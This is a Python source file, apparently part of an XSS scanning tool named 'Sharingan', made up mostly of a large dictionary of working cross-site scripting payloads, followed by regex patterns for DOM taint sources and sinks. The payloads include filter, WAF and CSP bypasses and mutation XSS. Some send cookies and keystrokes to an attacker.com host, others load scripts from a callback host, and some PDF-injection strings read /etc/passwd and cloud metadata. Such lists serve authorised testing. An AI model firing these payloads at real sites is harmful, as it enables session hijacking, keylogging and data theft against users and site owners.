#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════════════════════╗
║                                                                                      ║
║  ███████╗██╗  ██╗ █████╗ ██████╗ ██╗███╗   ██╗ ██████╗  █████╗ ███╗   ██╗         ║
║  ██╔════╝██║  ██║██╔══██╗██╔══██╗██║████╗  ██║██╔════╝ ██╔══██╗████╗  ██║         ║
║  ███████╗███████║███████║██████╔╝██║██╔██╗ ██║██║  ███╗███████║██╔██╗ ██║         ║
║  ╚════██║██╔══██║██╔══██║██╔══██╗██║██║╚██╗██║██║   ██║██╔══██║██║╚██╗██║         ║
║  ███████║██║  ██║██║  ██║██║  ██║██║██║ ╚████║╚██████╔╝██║  ██║██║ ╚████║         ║
║  ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═══╝        ║
║                                                                                      ║
║     Madara Uchiha's Sharingan — The Eye That Sees Every Vulnerability               ║
║                                                                                      ║
║  "The Sharingan reflects all that exists in this world and allows its owner          ║
║   to see through every deception." — Madara Uchiha                                  ║
║                                                                                      ║
║  DETECTION ARSENAL — 30 XSS Vectors                                                 ║
║  (Research: OWASP, PortSwigger, HackerOne, HackTricks, Snyk CVE 2019-2025,         ║
║   Intigriti, YesWeHack, Bugcrowd, PayloadsAllTheThings, Wikipedia CWE-79 data)      ║
║                                                                                      ║
║  ── INJECTION SURFACE ─────────────────────────────────────────────────────────     ║
║   01. Reflected XSS           — Context-aware: HTML/Attr/JS/CSS/URL/Template        ║
║   02. Stored XSS              — HTML forms (GET+POST), field-by-field               ║
║   03. DOM-Based XSS           — Static JS taint: 14 sources → 15 critical sinks     ║
║   04. DOM Fragment/Query      — URL hash/query string DOM injection                 ║
║   05. Blind XSS (OAST)        — Out-of-band deferred execution detection            ║
║   06. Second-Order XSS        — Store safely, render unsafely on another page       ║
║   07. Stored via JSON API     — REST/GraphQL body field injection                   ║
║   08. Path-Based XSS          — URL path segment reflection                         ║
║                                                                                      ║
║  ── HTTP TRANSPORT LAYER ───────────────────────────────────────────────────────    ║
║   09. Header Injection XSS    — 16 headers: Referer, X-Forwarded-*, Via, Origin    ║
║   10. Cookie-Based XSS        — Cookie value reflected in response body             ║
║   11. Web Cache Poisoning     — Unkeyed header + cache hit = stored for all users   ║
║                                                                                      ║
║  ── ENDPOINT SPECIAL CASES ─────────────────────────────────────────────────────   ║
║   12. JSONP Endpoint XSS      — Arbitrary callback function injection               ║
║   13. XSSI Detection          — Cross-site script inclusion, dynamic JS data leak   ║
║   14. Open Redirect → XSS     — javascript: URI via 32 redirect param names         ║
║   15. SVG / File Upload XSS   — Malicious SVG, polyglot upload vectors              ║
║   16. Server-Side XSS → PDF   — HTML injection into PDF generator bots             ║
║   17. Markdown / Rich Text    — [link](javascript:), ![x](js:), raw HTML in MD     ║
║                                                                                      ║
║  ── CLIENT-SIDE ANALYSIS ───────────────────────────────────────────────────────   ║
║   18. postMessage XSS         — Wildcard addEventListener, no origin check          ║
║   19. Prototype Pollution     — __proto__ → DOM XSS gadget chains                  ║
║   20. DOM Clobbering          — id/name attr overwrites global JS variables         ║
║   21. Mutation XSS (mXSS)     — DOMPurify bypass, browser parser mutations         ║
║   22. Client-Side Template    — AngularJS sandbox, Vue v-html, React dSIH          ║
║   23. Framework Detection     — Angular/Vue/React/jQuery/Handlebars risk map        ║
║                                                                                      ║
║  ── EVASION & ENCODING ─────────────────────────────────────────────────────────   ║
║   24. WAF Detection + Bypass  — Auto-triggers: case, whitespace, null, encode      ║
║   25. Encoding Bypass         — URL/HTML/Unicode/base64/UTF-7/charCode variants    ║
║                                                                                      ║
║  ── CONFIGURATION AUDIT ────────────────────────────────────────────────────────   ║
║   26. CSP Deep Audit          — unsafe-inline/eval, wildcards, JSONP domains       ║
║   27. Security Header Audit   — 9 headers INFO→CRITICAL with fix guidance          ║
║   28. Dangling Markup Inject  — Cross-domain data capture via dangling src/href    ║
║   29. Self-XSS + Escalation   — Detect + suggest CSRF chain, clickjacking paths   ║
║   30. iframe/srcdoc Injection — srcdoc, data:, object, embed src XSS vectors      ║
║                                                                                      ║
║  ⚠  LEGAL: Authorized security testing ONLY. You assume ALL liability.             ║
╚══════════════════════════════════════════════════════════════════════════════════════╝
"""

import argparse, sys, os, re, time, json, random, string, threading, socket
import http.server, urllib.parse, base64, hashlib
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse, urljoin, quote, unquote
from collections import defaultdict

# ── auto-install ────────────────────────────────────────────────────────────────────
for _pkg, _imp in [("requests","requests"),("bs4","bs4"),("colorama","colorama")]:
    try: __import__(_imp)
    except ImportError: os.system(f"pip3 install {_pkg} --break-system-packages -q")

import requests
from requests.packages.urllib3.exceptions import InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
from bs4 import BeautifulSoup
from colorama import Fore, Style, init as _ci; _ci(autoreset=True)

R=Fore.RED; G=Fore.GREEN; Y=Fore.YELLOW; C=Fore.CYAN; M=Fore.MAGENTA
W=Fore.WHITE; BR=Style.BRIGHT; RS=Style.RESET_ALL
SCOL={"CRITICAL":Fore.RED+BR,"HIGH":Fore.RED,"MEDIUM":Fore.YELLOW+BR,"LOW":Fore.YELLOW,"INFO":Fore.CYAN}

# ══════════════════════════════════════════════════════════════════════════════════════
#  P A Y L O A D   A R S E N A L
#  Sources: OWASP XSS Filter Evasion Cheatsheet, PortSwigger XSS Cheat Sheet,
#  PayloadsAllTheThings, HackTricks book.hacktricks.xyz, HackerOne disclosed reports,
#  Intigriti monthly XSS challenges 2023-2024, Snyk CVE database, Cure53 mXSS research,
#  Masato Kinugawa mutation XSS research, buer.haus DOM clobbering research
# ══════════════════════════════════════════════════════════════════════════════════════
P = {

# ── Context-detection probes (unique markers, not actual XSS payloads) ─────────────
"probe": [
    "SHRNGN{M}",
    "<SHRNGN{M}>",
    "'SHRNGN{M}'",
    "\"SHRNGN{M}\"",
    "{{SHRNGN{M}}}",
    "${SHRNGN{M}}",
    "javascript:SHRNGN{M}",
    "`SHRNGN{M}`",
],

# ── 01. REFLECTED — all HTML-breaking vectors ───────────────────────────────────────
"reflected": [
    # Script tags
    "<script>alert(document.domain)</script>",
    "<script>alert(1)</script>",
    "<SCRIPT>alert(1)</SCRIPT>",
    "</script><script>alert(1)</script>",
    "'><script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    # SVG
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<svg onload=alert(document.domain)>",
    # img/audio/video events
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.domain)>",
    "'><img src=x onerror=alert(1)>",
    "\"><img src=x onerror=alert(1)>",
    "<audio src=x onerror=alert(1)>",
    "<video><source onerror=alert(1)>",
    "<video onloadstart=alert(1) src=x>",
    # body/form/input autofocus
    "<body onload=alert(1)>",
    "<body onpageshow=alert(1)>",
    "<input autofocus onfocus=alert(1)>",
    "<select autofocus onfocus=alert(1)>",
    "<textarea autofocus onfocus=alert(1)>",
    "<details open ontoggle=alert(1)>",
    # Lesser-known elements
    "<marquee onstart=alert(1)>",
    "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    # iframe / srcdoc / data:
    "<iframe onload=alert(1)>",
    "<iframe src=\"javascript:alert(1)\">",
    "<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
    # formaction
    "<form action=javascript:alert(1)><button>go</button></form>",
    "<button formaction=javascript:alert(1)>go</button>",
    # SVG animate
    "<svg><animate onbegin=alert(1) attributeName=x>",
    "<svg><animatetransform onbegin=alert(1) attributeName=x>",
    # Context breakout helpers
    "</title><script>alert(1)</script>",
    "</textarea><script>alert(1)</script>",
    "</style><script>alert(1)</script>",
    "--><script>alert(1)</script>",
    # href
    "<a href=javascript:alert(1)>click</a>",
    # meta refresh
    "<meta http-equiv=refresh content=\"0;url=javascript:alert(1)\">",
    # object data:
    "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    # base tag hijack
    "<base href=javascript:alert(1)//>",
],

# ── 02. FILTER BYPASS — whitespace, null bytes, comments, case mixing ───────────────
"filter_bypass": [
    # Case
    "<ScRiPt>alert(1)</ScRiPt>",
    "<IMG SRC=x oNeRrOr=alert(1)>",
    # Whitespace variants (tab, LF, CR, FF, VT)
    "<img\tsrc=x\tonerror=alert(1)>",
    "<img\nsrc=x\nonerror=alert(1)>",
    "<img\rsrc=x\ronerror=alert(1)>",
    "<img\x0csrc=x\x0conerror=alert(1)>",
    "<img\x0bsrc=x\x0bonerror=alert(1)>",
    # Slash tricks
    "<img/src=x/onerror=alert(1)>",
    "<svg/onload=alert(1)//>",
    "<svg////////onload=alert(1)>",
    # Null bytes (bypass naive string checks)
    "<scr\x00ipt>alert(1)</scr\x00ipt>",
    "<img src=\x00x onerror=alert(1)>",
    # HTML comment insertion
    "<scr<!---->ipt>alert(1)</scr<!---->ipt>",
    "<!-<img src=x onerror=alert(1)>->",
    # No-parentheses tricks (bypass alert( filters)
    "<img src=x onerror=\"window.onerror=alert;throw 1\">",
    "<img src=x onerror=alert`1`>",
    "<script>throw/a/,alert(1)//</script>",
    # Bracket notation (bypass keyword filters)
    "<script>window['alert'](1)</script>",
    "<script>top['alert'](1)</script>",
    "<script>self['alert'](1)</script>",
    "<script>parent['alert'](1)</script>",
    # Prototype chain execution
    "<script>[]['constructor']['constructor']('alert(1)')()</script>",
    "<script>{}.constructor.constructor('alert(1)')()</script>",
    "<script>Function('alert(1)')()</script>",
    # Encoding tricks inside eval
    "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>",
    "<script>eval(atob('YWxlcnQoZG9jdW1lbnQuZG9tYWluKQ=='))</script>",
    # Indirect eval
    "<script>(0,eval)('alert(1)')</script>",
    # Timer string exec
    "<script>setTimeout('alert(1)',0)</script>",
    "<script>setInterval('alert(1)',99999)</script>",
    # Dynamic import (modern browsers)
    "<script>import('data:text/javascript,alert(1)')</script>",
    # Double/broken tags (browser autocomplete)
    "<<script>alert(1)//<</script>",
    "<script <script>alert(1)</script>>",
    # Semicolon-less JS
    "<script>$=1,alert($)</script>",
    # Custom tags with events
    "<xss id=x tabindex=1 onfocus=alert(1)></xss>",
    "<custom-tag onpointerover=alert(1)>hover</custom-tag>",
    # Lesser-known events
    "<body onhashchange=alert(1)>",
    "<audio autoplay oncanplay=alert(1)>",
    "<input oninput=alert(1)>",
    # Script with junk attributes (WAF trick)
    "<script ~~~>confirm(1)</script ~~~>",
    "<script x>alert('XSS')<script y>",
    # img alt+lang concatenation trick
    "<img src=1 alt=al lang=ert onerror=top[alt+lang](0)>",
    # x:prompt eval(src) trick
    "<img src=x:prompt(eval(alt)) onerror=eval(src) alt=String.fromCharCode(88,83,83)>",
],

# ── 03. ENCODING BYPASS ─────────────────────────────────────────────────────────────
"encoding": [
    # URL single-encode
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    # URL double-encode
    "%253Cscript%253Ealert(1)%253C%252Fscript%253E",
    # HTML decimal entities
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    # HTML hex lowercase
    "&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;",
    # HTML hex uppercase
    "&#X3C;script&#X3E;alert(1)&#X3C;/script&#X3E;",
    # Unicode escape
    "\u003cscript\u003ealert(1)\u003c/script\u003e",
    # Mixed entity in handler
    "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
    "<img src=x onerror=\u0061\u006c\u0065\u0072\u0074(1)>",
    # base64 iframe
    "<iframe src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    # base64 object
    "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    # UTF-7 (legacy servers, no charset enforcement)
    "+ADw-script+AD4-alert(1)+ADw-/script+AD4-",
    # CSS expression (IE)
    "<div style=\"xss:expre\\0073sion(alert(1))\">",
    "<div style=\"width:expression(alert(1))\">",
    # BOM prefix charset shift mXSS
    "\xef\xbb\xbf<script>alert(1)</script>",
    # Percent-encoded letter inside tag name
    "<scr%69pt>alert(1)</scr%69pt>",
    # String concat location
    "<svg/onload=location=`javas`+`cript:ale`+`rt%2`+`81%2`+`9`;>",
    # Unicode in identifier
    "<script>$=1,\u0061lert($)</script>",
    # eval nested unicode
    "<</script/script><script>eval('\\u'+'0061'+'lert(1)')//</script>",
],

# ── 04. JAVASCRIPT CONTEXT ──────────────────────────────────────────────────────────
"js_context": [
    "';alert(1)//",
    "\";alert(1)//",
    "`;alert(1)//",
    "'-alert(1)-'",
    "\"-alert(1)-\"",
    "${alert(1)}",
    "${alert(document.domain)}",
    "};alert(1)//",
    "\\';alert(1)//",
    "1);alert(1)//",
    "1,alert(1)//",
    "\",alert(1),\"",
    "`${alert(1)}`",
    "/;alert(1)//",
    "*/alert(1)/*",
    "\\u0061lert(1)",
],

# ── 05. ATTRIBUTE CONTEXT ───────────────────────────────────────────────────────────
"attr_context": [
    "\" onmouseover=\"alert(1)",
    "' onmouseover='alert(1)",
    "\" onfocus=\"alert(1)\" autofocus=\"",
    "\" onmouseenter=\"alert(1)\"",
    "\" onclick=\"alert(1)\"",
    "\" onpointerdown=\"alert(1)\"",
    "\" onpointerover=\"alert(1)\"",
    # href-style
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "javascript&#58;alert(1)",
    "javascript&#x3A;alert(1)",
    "&#106;avascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "vbscript:alert(1)",
    # src-style
    "x\" onerror=\"alert(1)",
    # style expression
    "expression(alert(1))",
    # SVG animate href
    "javascript:alert(1);",
],

# ── 06. HTML CONTEXT SPECIAL ────────────────────────────────────────────────────────
"html_context": [
    # math namespace mutation
    "<math><annotation-xml encoding=\"text/html\"><img src=x onerror=alert(1)></annotation-xml></math>",
    # SVG foreignObject
    "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
    # noscript mutation
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    # table injection
    "<table><tbody><tr><td><img src=x onerror=alert(1)>",
    # iframe srcdoc nested
    "<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    "<iframe srcdoc='&lt;script&gt;alert(1)&lt;/script&gt;'>",
    # XHTML namespace
    "<something:script xmlns:something=\"http://www.w3.org/1999/xhtml\">alert(1)</something:script>",
    # CDATA in SVG script
    "<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg>",
    "<svg><script><![CDATA[alert(1)]]></script></svg>",
    # form action formaction
    "<form action=javascript:alert(1)><input type=submit>",
    "<button form=x formaction=javascript:alert(1)>",
],

# ── 07. DOM-BASED PAYLOADS ──────────────────────────────────────────────────────────
"dom": [
    "#<script>alert(1)</script>",
    "#<img src=x onerror=alert(1)>",
    "#\"><img src=x onerror=alert(1)>",
    "#'-alert(1)-'",
    "#javascript:alert(1)",
    "?xss=<script>alert(1)</script>",
    "?xss=<img src=x onerror=alert(1)>",
    "?xss=javascript:alert(1)",
    "#\\\";alert(1)//",
    "?__proto__[innerHTML]=<img src=x onerror=alert(1)>",
],

# ── 08. MUTATION XSS (mXSS) — Masato Kinugawa / Cure53 research ────────────────────
"mxss": [
    # style+style mutation
    "<div><style><style/><img src=x onerror=alert(1)/>",
    # noscript mutation
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    # table mutation
    "<table><tbody><tr><td><img src=x onerror=alert(1)>",
    # SVG foreignObject
    "<svg><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
    # math annotation-xml
    "<math><annotation-xml encoding=\"text/html\"><img src=x onerror=alert(1)></annotation-xml></math>",
    # noembed/noframes
    "<noembed><img src=x onerror=alert(1)></noembed>",
    "<noframes><img src=x onerror=alert(1)></noframes>",
    # BOM + charset shift
    "\xef\xbb\xbf<script>alert(1)</script>",
    # DOMPurify cid: bypass (Intigriti 2023)
    "<a id=x><a id=x name=y href=\"cid:&quot;onerror=alert(1)//\">",
    # CDATA script
    "<svg><script><![CDATA[alert(1)]]></script></svg>",
    # p+img mutation
    "<p><img src=x onerror=alert(1)></p>",
    # form autofocus mutation
    "<form><input type=submit value=XSS onfocus=alert(1) autofocus>",
],

# ── 09. CSTI — Client-Side Template Injection ───────────────────────────────────────
"csti": [
    # Detection probes
    "{{7*7}}",
    "{{7*'7'}}",
    # AngularJS v1 sandbox escapes (various versions)
    "{{constructor.constructor('alert(1)')()}}",
    "{{$eval.constructor('alert(1)')()}}",
    "{{$on.constructor('alert(1)')()}}",
    "{{'a'.constructor.prototype.charAt=[].join;$eval('x=1}};alert(1)//');}}",
    # AngularJS with ng-app
    "<div ng-app>{{constructor.constructor('alert(1)')()}}</div>",
    # Vue.js
    "${7*7}",
    "{{_c('img',{attrs:{src:'x',onerror:'alert(1)'}})}}",
    # Handlebars
    "{{#with \"s\" as |string|}}{{#with \"e\"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub \"constructor\")}}{{this.pop}}{{/with}}{{/with}}{{/with}}",
    # Generic expression engines
    "<%=7*7%>",
    "#{7*7}",
    "*{7*7}",
    "[[$7*7]]",
],

# ── 10. PROTOTYPE POLLUTION → DOM XSS gadgets ──────────────────────────────────────
"prototype_pollution": [
    "?__proto__[transport_url]=data:,alert(1)",
    "?__proto__[src]=data:,alert(1)",
    "?__proto__[innerHTML]=<img src=x onerror=alert(1)>",
    "?__proto__[onload]=alert(1)",
    "?constructor[prototype][transport_url]=data:,alert(1)",
    "?__proto__[srcdoc]=<script>alert(1)</script>",
    "?a[__proto__][xss]=alert(1)",
    "?__proto__[url]=javascript:alert(1)",
    "?__proto__[action]=javascript:alert(1)",
    "?__proto__[activeElement]=x",
],

# ── 11. DOM CLOBBERING — buer.haus 2024, PortSwigger DOM clobbering labs ────────────
"dom_clobbering": [
    "<a id=x href=javascript:alert(1)>",
    "<a id=defaultAvatar><a id=defaultAvatar name=avatar href=\"cid:&quot;onerror=alert(1)//\">",
    "<img id=x name=y src=1 onerror=alert(1)>",
    "<iframe id=mGlobals name=xss srcdoc=\"<a id='xss' href='javascript:alert(1)'></a>\">",
    "<form id=x><input name=nodeName><input name=action value=javascript:alert(1)>",
    "<a id=config><a id=config name=transport_url href=data:,alert(1)>",
],

# ── 12. OPEN REDIRECT → XSS (javascript: URI) ──────────────────────────────────────
"open_redirect": [
    "javascript:alert(1)",
    "JaVaScRiPt:alert(1)",
    "javascript:alert(document.domain)",
    "javascript://%0Aalert(1)",
    "javascript://comment%0Aalert(1)",
    "/%09/javascript:alert(1)",
    "/%5cjavascript:alert(1)",
    "//javascript:alert(1)",
    "/\\javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
    "/%2Fjavascript:alert(1)",
    "///javascript:alert(1)",
],

# ── 13. MARKDOWN / RICH TEXT XSS — Snyk CVE-2024-21535, HackTricks ─────────────────
"markdown": [
    # Link syntax
    "[click me](javascript:alert(1))",
    "[x](javascript:alert(document.domain))",
    # Image syntax
    "![x](javascript:alert(1))",
    "![x](data:text/html,<script>alert(1)</script>)",
    # Inline HTML (many MD renderers allow raw HTML)
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<a href=javascript:alert(1)>click</a>",
    # iframe srcdoc in markdown
    "<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    # Table injection
    "| col1 | col2 |\n|------|------|\n| <img src=x onerror=alert(1)> | val |",
],

# ── 14. SERVER-SIDE XSS → PDF — PortSwigger research, HackTricks, HackerOne ────────
"pdf_xss": [
    # Headless browser / wkhtmltopdf / PhantomJS payloads
    "<script>document.write(document.location)</script>",
    "<script>x=new XMLHttpRequest;x.onload=function(){document.write(this.responseText)};x.open('GET','file:///etc/passwd');x.send();</script>",
    "<iframe src=file:///etc/passwd></iframe>",
    "<img src=\"x\" onerror=\"document.write(window.location)\">",
    # SVG in PDF
    "<svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"><circle r=\"10\"/></svg>",
    # SSRF via PDF
    "<iframe src=\"http://169.254.169.254/latest/meta-data/\"></iframe>",
    # External resource load detection
    "<img src=\"http://{CB}/pdf?p=\" + document.cookie>",
],

# ── 15. SVG UPLOAD PAYLOADS ─────────────────────────────────────────────────────────
"svg_upload": [
    "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"><circle r=\"10\"/></svg>",
    "<?xml version=\"1.0\"?><svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>",
    "<?xml version=\"1.0\" standalone=\"no\"?><!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\"><svg version=\"1.1\" xmlns=\"http://www.w3.org/2000/svg\" onload=\"alert(document.domain)\"><foreignObject><script>alert(2)</script></foreignObject></svg>",
    "<svg xmlns=\"http://www.w3.org/2000/svg\"><foreignObject><img src=x onerror=alert(1)></foreignObject></svg>",
    "<svg xmlns=\"http://www.w3.org/2000/svg\"><foreignObject width=\"500\" height=\"500\"><iframe xmlns=\"http://www.w3.org/1999/xhtml\" src=\"javascript:alert(1)\" width=\"400\" height=\"250\"/></foreignObject></svg>",
],

# ── 16. BLIND XSS (OAST) ────────────────────────────────────────────────────────────
"blind": [
    "<script src=\"http://{CB}/s.js\"></script>",
    "<img src=x onerror=\"var s=document.createElement('script');s.src='http://{CB}/x.js';document.body.appendChild(s)\">",
    "<svg onload=\"fetch('http://{CB}/x?c='+document.cookie)\">",
    "<script>new Image().src='http://{CB}/b?h='+document.location</script>",
    "\"><script src=http://{CB}/x.js></script>",
    "<script>setTimeout(function(){fetch('http://{CB}/c?c='+document.cookie)},500)</script>",
    "<iframe onload=\"this.contentWindow.location='http://{CB}/?l='+document.location\">",
    "<script>document.write('<img src=\"http://{CB}/d?c='+escape(document.cookie)+'\">')</script>",
],

# ── 17. WAF EVASION ─────────────────────────────────────────────────────────────────
"waf_bypass": [
    # Backtick template literal
    "<script>alert`1`</script>",
    # window.onerror trick
    "<img src=x onerror=\"window.onerror=alert;throw 1\">",
    # IE conditional comment
    "<!--[if gte IE 4]><SCRIPT>alert('XSS');</SCRIPT><![endif]-->",
    # Unicode in alert identifier
    "<script>$=1,\u0061lert($)</script>",
    # SVG id-based
    "<svg id=x;onload=alert(1)>",
    "<svg id=`x`onload=alert(1)>",
    # eval unicode escape
    "<</script/script><script>eval('\\u'+'0061'+'lert(1)')//</script>",
    # Custom element onfocus
    "<xss id=x tabindex=1 onfocus=alert(1)></xss>",
    # srcdoc iframe
    "<iframe src=\"\"/srcdoc='<svg onload=alert(1)>'>",
    # SVG image alt+lang
    "<img src=1 alt=al lang=ert onerror=top[alt+lang](0)>",
    # String concat location jump
    "<svg/onload=location=`javas`+`cript:ale`+`rt%2`+`81%2`+`9`;>",
    # Junk attribute bypass
    "<script ~~~>confirm(1)</script ~~~>",
    "<script x>alert('XSS')<script y>",
    # x:prompt eval src
    "<img src=x:prompt(eval(alt)) onerror=eval(src) alt=String.fromCharCode(88,83,83)>",
    # decodeURIComponent
    "<svg onload=eval(decodeURIComponent('alert%281%29'))>",
    # Promise chain
    "<script>Promise.resolve().then(()=>alert(1))</script>",
],

# ── 18. CSP BYPASS PAYLOADS ─────────────────────────────────────────────────────────
"csp_bypass": [
    "<script src=data:,alert(1)></script>",
    "<object data=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==>",
    "<script src=\"https://accounts.google.com/o/oauth2/revoke?callback=alert(1)\"></script>",
    "<meta http-equiv=refresh content=\"0;url=javascript:alert(1)\">",
    "<base href=javascript:alert(1)//>",
    "<div ng-app ng-csp>{{$eval.constructor('alert(1)')()}}</div>",
    "<iframe srcdoc=\"<script>alert(1)</script>\">",
    "<iframe src=\"javascript:alert(1)\">",
    # Nonce theft via same-origin iframe (PortSwigger 2024)
    "<iframe src=/path/to/upload/file.svg>",
    # Form action hijack (PortSwigger 2024) - collects credentials with no JS
    "<form action=https://attacker.com/steal><input name=csrf value=\"",
],

# ── 19. POLYGLOTS ───────────────────────────────────────────────────────────────────
"polyglot": [
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
    "'\"</script><svg/onload=alert(1)>",
    "\"><img src=x onerror=alert(1)><!--",
    "'\"--></style></script>--><svg onload=alert(1)>",
    "--><script>alert(1)</script><!--",
    "<script>/*'/*`/*\"/*</script><html \" onmouseover=/*<svg/*/onload=alert()//\">",
    "0\"onclick=\"alert(1)\"0",
    "\"><svg/onload=alert(1)//\"",
    "<iframe/src=\"data:text/html,<svg onload=alert(1)>\">",
],

# ── 20. SECOND-ORDER XSS PROBES ─────────────────────────────────────────────────────
"second_order": [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "\" onmouseover=\"alert(1)\" x=\"",
    "' onmouseover='alert(1)' x='",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)><summary>x</summary></details>",
    "<!--<img src=x onerror=alert(1)>-->",
    "[click](javascript:alert(1))",
],

# ── 21. JSON API INJECTION ──────────────────────────────────────────────────────────
"json_xss": [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "\"><script>alert(1)</script>",
    "';alert(1)//",
    "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
    "\"},{\"x\":\"<script>alert(1)</script>",
    "\",\"xss\":\"<img src=x onerror=alert(1)>",
],

# ── 22. DANGLING MARKUP INJECTION ───────────────────────────────────────────────────
"dangling_markup": [
    "\"><img src='//DMRK_SERVER?x=",
    "'><img src='//DMRK_SERVER?x=",
    "\"><a href='//DMRK_SERVER?x=",
    "\"><form action='//DMRK_SERVER'>",
    "\"><table background='//DMRK_SERVER?x=",
    "\"><img src=\"//DMRK_SERVER/steal?",
    # iframe name dangling (PortSwigger 2023)
    "<iframe name=\"//DMRK_SERVER/?",
],

# ── 23. HEADER INJECTION ────────────────────────────────────────────────────────────
"header": [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "'><script>alert(1)</script>",
    "\"-alert(1)-\"",
    "')-alert(1)//",
    "</script><svg onload=alert(1)>",
    "';alert(String.fromCharCode(88,83,83))//",
],

# ── 24. iframe / srcdoc / object / embed injection ──────────────────────────────────
"iframe_srcdoc": [
    # Nested srcdoc (HackerOne disclosed FreshRSS CVE 2024)
    "<iframe srcdoc=\"<img src=x onerror=alert(1)>\">",
    "<iframe srcdoc=\"&lt;script&gt;alert(1)&lt;/script&gt;\">",
    "<iframe srcdoc=\"<svg onload=alert(1)>\">",
    # iframe src data:
    "<iframe src=\"data:text/html,<script>alert(1)</script>\">",
    "<iframe src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    # object / embed
    "<object data=\"data:text/html,<script>alert(1)</script>\">",
    "<embed src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\" type=\"image/svg+xml\">",
    # srcdoc + angular (BugPoC 2020 challenge technique)
    "<iframe srcdoc=\"<div ng-app>{{constructor.constructor('alert(1)')()}}</div>\">",
],

# ── 25. XSSI DETECTION PROBES ───────────────────────────────────────────────────────
"xssi": [
    # These are detection strings, not injection payloads
    # We look for these in JS file responses that differ auth vs no-auth
    "var ",
    "window.",
    "angular.callbacks",
    "callback(",
],

# ── 26. STORED HIGH-IMPACT ──────────────────────────────────────────────────────────
"stored": [
    "<script>document.location='https://attacker.com/c?c='+document.cookie</script>",
    "<img src=x onerror=\"this.src='https://attacker.com/?c='+btoa(document.cookie)\">",
    "<svg/onload=fetch('https://attacker.com/?c='+btoa(document.cookie))>",
    "<script>document.onkeypress=function(e){new Image().src='https://attacker.com/k?k='+e.key}</script>",
    "<script>document.forms[0].action='https://attacker.com/steal'</script>",
],
}

# ══════════════════════════════════════════════════════════════════════════════════════
#  STATIC ANALYSIS PATTERNS
# ══════════════════════════════════════════════════════════════════════════════════════

# DOM taint sources (PortSwigger DOM XSS testing guide)
DOM_SOURCES = [
    r"location\.hash", r"location\.search", r"location\.href",
    r"document\.URL", r"document\.referrer", r"window\.name",
    r"document\.cookie", r"localStorage\.", r"sessionStorage\.",
    r"document\.documentURI", r"document\.baseURI",
    r"history\.pushState", r"history\.replaceState",
    r"URLSearchParams", r"new URL\(",
]

# DOM sinks by severity
DOM_SINKS = {
    "CRITICAL": [
        r"innerHTML\s*=", r"outerHTML\s*=", r"document\.write\s*\(",
        r"document\.writeln\s*\(", r"\beval\s*\(", r"\bFunction\s*\(",
        r"setTimeout\s*\(\s*['\"]", r"setInterval\s*\(\s*['\"]",
        r"execScript\s*\(", r"range\.createContextualFragment\s*\(",
        r"insertAdjacentHTML\s*\(",
    ],
    "HIGH": [
        r"location\.href\s*=", r"location\.assign\s*\(",
        r"location\.replace\s*\(", r"\.src\s*=", r"\.action\s*=",
        r"\.srcdoc\s*=", r"window\.open\s*\(",
    ],
    "MEDIUM": [
        r"\.setAttribute\s*\(", r"\.setAttributeNS\s*\(",
        r"jQuery\s*\(\s*location", r"\$\s*\(\s*location",
        r"\$\s*\(\s*['\"]#",
    ],
}

